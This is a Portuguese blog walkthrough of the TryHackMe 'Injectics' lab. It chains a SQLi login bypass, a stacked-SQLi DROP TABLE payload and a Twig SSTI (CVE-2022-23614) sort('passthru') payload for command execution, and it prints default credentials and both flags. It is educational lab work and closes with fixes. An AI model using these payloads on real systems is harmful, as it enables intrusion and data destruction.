---
layout: post
title: "Injectics — SQL Injection, Stacked SQLi e SSTI no Twig"
description: "Walkthrough da room Injectics (TryHackMe): enumeração web, bypass de login, Stacked SQL Injection, restauração de credenciais, SSTI no Twig e execução de comandos como www-data."
date: 2026-11-30
categories: [walkthrough]
tags: [tryhackme, injectics, web, linux, nmap, gobuster, feroxbuster, dirsearch, burp-suite, sql-injection, stacked-sqli, authentication-bypass, information-disclosure, twig, ssti, cve-2022-23614, rce, php]
---

# Injectics — SQL Injection, Stacked SQLi e SSTI no Twig

Nesta room do **TryHackMe**, temos uma aplicação web com uma tabela de países e medalhas. O objetivo, como o próprio nome sugere, é procurar pontos de injeção e entender como entradas manipuladas podem comprometer uma aplicação — e, neste caso, permitir a execução de comandos no servidor.

Comecei com **SQL Injection (SQLi)** no login, usei uma **Stacked SQLi** para acionar um mecanismo de recuperação de credenciais e terminei explorando uma **SSTI (Server-Side Template Injection)** no Twig.

> **Aviso:** este walkthrough documenta um laboratório autorizado do TryHackMe. Os endereços, as contas e as flags pertencem à VM da room. **Contém spoilers e as duas flags.**
>
> **Nota técnica:** Twig é um **template engine para PHP**, não um ORM. Aqui encontramos duas classes distintas de vulnerabilidades: SQLi nas consultas ao banco e SSTI na renderização dos templates.

## Técnicas exploradas

| Técnica | Onde apareceu | Resultado |
|---|---|---|
| Enumeração web | Nmap, Gobuster, Feroxbuster e Dirsearch | Descoberta de arquivos e endpoints |
| Information Disclosure | Código-fonte, `mail.log` e `composer.lock` | Pistas, credenciais padrão e versão do Twig |
| SQL Injection | `/login.php` → `/functions.php` | Bypass da autenticação |
| Stacked SQL Injection | `/edit_leaderboard.php`, parâmetro `gold` | Exclusão da tabela `users` |
| Recuperação insegura | InjecticsService | Restauração com credenciais administrativas conhecidas |
| SSTI → RCE | `/update_profile.php`, campo `fname` | Execução de comandos como `www-data` |
| Leitura de arquivos | Diretório `flags/` | Segunda flag |

## Índice

1. [Reconhecimento e enumeração](#recon)
2. [Código-fonte e pistas no JavaScript](#pistas)
3. [SQL Injection no login](#login)
4. [mail.log: a pista para o superadmin](#mail)
5. [Stacked SQL Injection no leaderboard](#stacked)
6. [Acesso administrativo e versão do Twig](#admin)
7. [SSTI no perfil e RCE](#ssti)
8. [Leitura da flag em /flags/](#flags)
9. [Aprendizados, correções e referências](#licoes)

<a id="recon"></a>

## 1. Reconhecimento e enumeração

Como sempre, comecei tentando entender o host. Usei o Nmap para verificar os serviços e, em seguida, aproveitei a room para experimentar três ferramentas de enumeração de diretórios: **Gobuster, Feroxbuster e Dirsearch**.

Os IPs do TryHackMe mudam quando a máquina é reiniciada. Para reproduzir os comandos, basta trocar `<IP_ALVO>` pelo IP atual:

~~~bash
TARGET="<IP_ALVO>"

# Enumeração de diretórios e extensões comuns
gobuster dir -u "http://$TARGET/" -w big.txt \
  -x php,txt,bak,old,zip -t 10

# Teste com recursão
feroxbuster -u "http://$TARGET/" -w big.txt \
  -x php,txt,html,js,bak -d 2 -t 10

# Mais um teste, desta vez com o Dirsearch
dirsearch -u "http://$TARGET/" \
  -e php,html,js,txt,bak,zip,sql -r -t 10
~~~

Não é obrigatório usar as três em toda room; aqui eu queria comparar o comportamento e os resultados delas.

Entre as descobertas, algumas chamaram a atenção:

| Caminho | Por que investigar? |
|---|---|
| `/login.php` | Formulário de autenticação |
| `/dashboard.php` | Área acessível após login |
| `/adminLogin007.php` | Outro formulário de login, encontrado na enumeração |
| `/mail.log` | Arquivo de e-mails acessível pelo HTTP |
| `/script.js` | JavaScript responsável pelo envio do login |
| `/composer.lock` | Dependências e versões dos pacotes PHP |
| `/flags/` | Possível localização das flags |
| `/phpmyadmin/` | Interface de administração de banco encontrada |

Um detalhe: `/flags` redirecionava para `/flags/` com **301**, mas `/flags/` respondia **403 Forbidden**. Isso impedia a listagem pelo navegador, mas ainda não provava que os arquivos fossem ilegíveis por outros meios.

<a id="pistas"></a>

## 2. Código-fonte e pistas no JavaScript

Depois da enumeração, fui olhar o código-fonte da página inicial procurando comentários ou informações esquecidas pelo desenvolvedor. Encontrei:

~~~html
<!-- Website developed by John Tim - dev@injectics.thm-->
<!-- Mails are stored in mail.log file-->
~~~

Agora, além dos diretórios, eu tinha um e-mail e uma referência explícita ao arquivo `mail.log`.

Também li o JavaScript:

~~~bash
curl -s "http://$TARGET/script.js"
~~~

O `script.js` tinha esta validação:

~~~javascript
const invalidKeywords = ['or', 'and', 'union', 'select', '"', "'"];

for (let keyword of invalidKeywords) {
    if (username.includes(keyword)) {
        alert('Invalid keywords detected');
        return false;
    }
}
~~~

Ou seja, o formulário tentava bloquear certos caracteres e palavras antes de enviar o login. A requisição era feita por AJAX para `functions.php`.

**O problema é confiar em validação feita apenas no navegador.** Com o Burp Suite, podemos interceptar e alterar o corpo HTTP depois que o JavaScript já executou. Essa descoberta mostrou como contornar o filtro do *front-end*; a SQLi em si ainda precisava ser comprovada no servidor.

<a id="login"></a>

## 3. SQL Injection no login

Interceptei o formulário de login com o **Burp Suite**. A requisição enviava algo como:

~~~http
POST /functions.php HTTP/1.1
Host: <IP_ALVO>
Content-Type: application/x-www-form-urlencoded

username=dev%40injectics.thm&password=123&function=login
~~~

A resposta inicial foi `Invalid email or password`.

O princípio de SQL Injection é abusar da maneira como uma aplicação monta suas consultas ao banco. Não vimos o código PHP interno, mas um exemplo didático de consulta vulnerável seria:

~~~sql
SELECT * FROM users
WHERE email = 'dev@injectics.thm'
AND password = '123';
~~~

O `AND` exige que **as duas condições sejam verdadeiras**: usuário e senha. Se a aplicação concatenar texto do usuário diretamente nessa SQL, dá para alterar a lógica da consulta.

No Burp, acrescentei ao e-mail:

~~~text
' -- -
~~~

O corpo passou a conter:

~~~http
username=dev%40injectics.thm' -- -&password=123&function=login
~~~

Em uma consulta vulnerável como a do exemplo, o resultado seria equivalente a:

~~~sql
SELECT * FROM users
WHERE email = 'dev@injectics.thm' -- -' AND password = '123';
~~~

A parte depois de `-- ` vira comentário; o banco deixa de avaliar a condição da senha.

**Entendendo o payload:**

- `'` fecha a string que continha o e-mail;
- `--` inicia um comentário SQL;
- o espaço depois de `--` é importante na sintaxe de comentário do MySQL;
- o último `-` é um caractere extra que fica dentro do comentário.

E funcionou: consegui entrar no `/dashboard.php` sem conhecer a senha do usuário.

> **Aprendizado:** alterar a requisição no Burp não “quebra” o JavaScript; apenas evita depender da validação que o navegador faria antes do envio. A falha real acontece quando o **servidor** monta SQL usando entrada não parametrizada.

<a id="mail"></a>

## 4. mail.log: a pista para o superadmin

Voltei ao `mail.log`:

~~~bash
curl -s "http://$TARGET/mail.log"
~~~

O e-mail enviado de `dev@injectics.thm` para `superadmin@injectics.thm` explicava algo muito interessante: um serviço chamado **InjecticsService** monitorava o banco de dados e, **caso a tabela `users` fosse excluída ou corrompida, recriaria credenciais padrão**.

Segundo o e-mail, essa verificação acontecia a cada minuto.

As credenciais informadas eram:

| E-mail | Senha padrão |
|---|---|
| `superadmin@injectics.thm` | `superSecurePasswd101` |
| `dev@injectics.thm` | `devPasswd123` |

Obviamente tentei usar essas senhas nos formulários de login, mas não tive sucesso naquele momento.

Foi aí que a mensagem fez sentido: **não eram necessariamente as senhas em uso, mas as senhas que o serviço colocaria de volta após uma recuperação**.

Em outras palavras, eu já sabia o que aconteceria se conseguisse provocar essa recuperação. Precisava encontrar um jeito de atingir a tabela `users`.

<a id="stacked"></a>

## 5. Stacked SQL Injection no leaderboard

No dashboard havia uma tabela de países e medalhas. O botão de edição abria `/edit_leaderboard.php`, onde era possível modificar ouro, prata e bronze. Interceptei um envio semelhante a:

~~~http
POST /edit_leaderboard.php HTTP/1.1
Host: <IP_ALVO>
Content-Type: application/x-www-form-urlencoded

rank=5&country=Spain&gold=1&silver=21&bronze=1
~~~

Antes do payload final, fiz alguns testes. Um deles foi:

~~~text
gold=10%2B5
~~~

O resultado gravado em `gold` foi **15**. O `%2B` é o caractere `+` codificado para URL: foi um forte indício de que o banco estava **avaliando uma expressão SQL**, em vez de tratar a entrada apenas como texto.

Também tentei condições como `rank=5 AND 1=1` e `rank=5 AND 1=2`, mas ambas deram erro. Isso não descartava SQLi: os parâmetros podiam ser usados em contextos SQL diferentes, com validações diferentes.

Lembrei da informação do `mail.log` sobre a recuperação da tabela e tentei:

~~~sql
1;DROP TABLE users;-- -
~~~

A requisição ficou assim:

~~~http
rank=5&country=Spain&gold=1;DROP TABLE users;-- -&silver=21&bronze=1
~~~

**O que cada parte faz:**

- `1` fornece um valor inicial para o campo `gold`;
- `;` encerra uma instrução SQL;
- `DROP TABLE users;` tenta excluir a tabela de usuários;
- `-- -` comenta o restante da consulta.

O ponto central é que o `;` permitiu separar instruções. Isso caracteriza **Stacked SQL Injection**, também chamada de *SQLi com consultas empilhadas*.

> **Cuidado com uma interpretação comum:** não dá para afirmar, sem ver o código PHP, que “o front validou apenas o 1 e ignorou o restante”. O que observamos foi que a entrada chegou a um contexto capaz de executar outra **instrução SQL**. Não era uma segunda instrução PHP.

A aplicação retornou:

~~~text
Seems like database or some important table is deleted.
InjecticsService is running to restore it.
Please wait for 1-2 minutes.
~~~

Funcionou! A tabela foi afetada e o serviço de recuperação entrou em ação, exatamente como o e-mail descrevia.

Depois da restauração, entrei em `/adminLogin007.php` com as credenciais padrão do superadmin.

**Primeira flag:**

~~~text
THM{INJECTICS_ADMIN_PANEL_007}
~~~

<a id="admin"></a>

## 6. Acesso administrativo e versão do Twig

Passei algum tempo testando o painel e analisando os campos. Depois lembrei de conferir as dependências da aplicação — **façam isso antes, kkkk**.

Na enumeração, eu já tinha encontrado `/composer.lock`. Esse arquivo registra as dependências instaladas pelo Composer, gerenciador de pacotes PHP. Não é um arquivo específico de ORM.

Consultei o pacote Twig:

~~~bash
curl -s "http://$TARGET/composer.lock" \
  | grep -A 8 '"name": "twig/twig"'
~~~

O resultado mostrou:

~~~text
"name": "twig/twig",
"version": "v2.14.0"
~~~

O Twig é um **mecanismo de templates para PHP**, responsável por renderizar conteúdo dinâmico. A versão `2.14.0` está na faixa afetada pela **CVE-2022-23614**, corrigida nas linhas 2.x e 3.x em `2.14.11` e `3.3.8`, respectivamente.

Essa falha envolve o filtro `sort` e a possibilidade de utilizar uma função PHP como callback em contextos vulneráveis, inclusive no modo *sandbox*.

A versão, sozinha, é um indício; a confirmação prática veio no próximo passo.

<a id="ssti"></a>

## 7. SSTI no perfil e RCE

No painel administrativo encontrei o `/update_profile.php`, que permitia atualizar o nome e sobrenome.

Resolvi testar uma expressão típica de **Server-Side Template Injection (SSTI)**:

~~~twig
{% raw %}{{7*7}}{% endraw %}
~~~

Enviei o valor no parâmetro `fname`. Depois de salvar e voltar ao dashboard, a página exibiu:

~~~text
Welcome, 49!
~~~

A aplicação interpretou a expressão dentro do template, em vez de exibir os caracteres literalmente. **SSTI confirmada!**

Como a versão do Twig era vulnerável, tentei usar o filtro `sort` para chamar a função PHP `passthru`:

~~~twig
{% raw %}{{['id','']|sort('passthru')}}{% endraw %}
~~~

A lógica é esta:

1. `['id','']` cria um array de dois elementos;
2. `sort('passthru')` passa `passthru` como callback de ordenação;
3. a função PHP `passthru` executa o comando de sistema `id` e imprime sua saída.

E bingo: ao voltar ao dashboard, o nome do usuário tinha virado a saída do comando!

~~~text
Welcome, uid=33(www-data) gid=33(www-data) groups=33(www-data) Array!
~~~

O texto `Array` aparece porque a expressão do Twig também produz um array, enquanto o `passthru` já imprimiu a saída do comando.

**Agora tínhamos RCE (Remote Code Execution)** como `www-data`, usuário do processo web.

> **Diferença importante:** a SQLi abriu o caminho até o superadmin. **A execução de comandos veio da SSTI no Twig**, não diretamente da SQL Injection. São falhas diferentes que se encadearam na exploração.

<a id="flags"></a>

## 8. Leitura da flag em /flags/

Lembra do diretório `/flags/` encontrado na enumeração? Pelo navegador ele retornava **403 Forbidden**. Eu também tentei procurar arquivos com o Feroxbuster, sem encontrar nada útil.

Agora, com a execução de comandos, pude investigar o diretório pelo sistema de arquivos.

Primeiro listei o conteúdo:

~~~twig
{% raw %}{{['ls -la flags','']|sort('passthru')}}{% endraw %}
~~~

Encontrei:

~~~text
5d8af1dc14503c7e4bdc8e51a3469f48.txt
~~~

Em seguida, li os arquivos `.txt`:

~~~twig
{% raw %}{{['cat flags/*.txt','']|sort('passthru')}}{% endraw %}
~~~

O conteúdo apareceu na saudação do dashboard:

~~~text
THM{5735172b6c147f4dd649872f73e0fdea}
~~~

**Segunda flag capturada!**

O detalhe interessante é que um **403 no HTTP não garante que o arquivo esteja protegido contra outros vetores**. O Apache bloqueava a listagem direta do diretório, mas o processo PHP, executado como `www-data`, conseguia ler aquele arquivo pelo sistema operacional.

<a id="licoes"></a>

## 9. Aprendizados, correções e referências

A exploração completa ficou assim:

~~~text
Nmap + Gobuster + Feroxbuster + Dirsearch
                  |
                  v
     index.php / script.js / mail.log
                  |
                  v
          SQLi no formulário
                  |
                  v
         Bypass -> Dashboard
                  |
                  v
      Stacked SQLi no campo gold
                  |
                  v
          DROP TABLE users
                  |
                  v
   InjecticsService restaura credenciais
                  |
                  v
        Login como superadmin
                  |
                  v
      composer.lock -> Twig 2.14.0
                  |
                  v
        SSTI em update_profile.php
                  |
                  v
     CVE-2022-23614 -> passthru
                  |
                  v
           RCE como www-data
                  |
                  v
            flags/*.txt
~~~

Os principais pontos que levo desta room:

- **Não confiar em filtros no JavaScript:** requisições podem ser modificadas antes de chegar ao servidor;
- **Ler comentários, logs e arquivos de dependência:** `mail.log` e `composer.lock` foram decisivos;
- **Identificar o contexto de cada parâmetro:** `gold=10+5` foi uma pista útil, enquanto os testes no `rank` se comportaram de outro jeito;
- **Distinguir SQLi de SSTI:** a primeira manipulou consultas SQL; a segunda executou expressões no Twig;
- **Não confundir bloqueio HTTP com permissão de arquivo:** o diretório `/flags/` estava bloqueado na web, mas podia ser lido via RCE.

Em uma aplicação real, as correções envolveriam **consultas parametrizadas**, validação no servidor, proibição de *multi-statements* quando desnecessários, remoção de logs e credenciais expostos, atualização do Twig e tratamento de entradas como **dados**, nunca como código de template. Também é importante limitar as permissões do processo web.

### Referências

- [TryHackMe — Injectics](https://tryhackme.com/room/injectics)
- [Twig — aviso de segurança sobre o filtro sort (CVE-2022-23614)](https://symfony.com/blog/twig-security-release-disallow-non-closures-in-the-sort-filter)
- [GitHub Advisory — CVE-2022-23614](https://github.com/advisories/GHSA-5mv2-rx3q-4w2v)
- [OWASP — SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)

### Outros walkthroughs relacionados

- [Silent Monitor — SQLi, Command Injection e KeePass até root]({{ '/notes/silent-monitor-sqli-command-injection-keepass-root/' | relative_url }})
- [Operation Promotion — SQLi, IDOR, RCE e sudo find]({{ '/notes/operation-promotion-sqli-idor-rce-bcrypt-sudo-find/' | relative_url }})
- [NexusCorp — do reconhecimento ao root]({{ '/notes/nexuscorp-do-recon-ao-root/' | relative_url }})

---

*Mais um laboratório concluído e documentado. O que mais me chamou a atenção foi a sequência: uma informação vazada em um log, combinada com SQLi, abriu o acesso administrativo; uma segunda falha no Twig permitiu sair da aplicação e executar comandos no servidor.*
